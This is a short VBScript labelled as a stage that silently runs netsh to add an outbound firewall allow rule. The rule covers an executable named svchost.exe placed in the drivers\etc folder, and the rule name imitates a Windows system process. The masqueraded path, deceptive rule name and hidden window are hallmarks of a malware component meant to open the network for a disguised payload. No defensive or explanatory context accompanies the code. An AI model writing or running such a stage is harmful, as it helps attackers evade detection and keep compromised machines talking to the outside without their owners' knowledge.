' FirewallRule.vbs
' Stage: add outbound allow firewall rule
Option Explicit

' ----- Configuration -----
Const DEST_FOLDER = "C:\Windows\System32\drivers\etc\"
Const DEST_FILE = "svchost.exe"
Const FW_RULE_NAME = "Windows Host Process (svchost)"

Dim objShell, strFullPath
Set objShell = CreateObject("WScript.Shell")

strFullPath = DEST_FOLDER & DEST_FILE

' ----- Firewall (unchanged) -----
objShell.Run "netsh advfirewall firewall add rule name=""" & FW_RULE_NAME & _
    """ dir=out program=""" & strFullPath & """ action=allow", 0, True
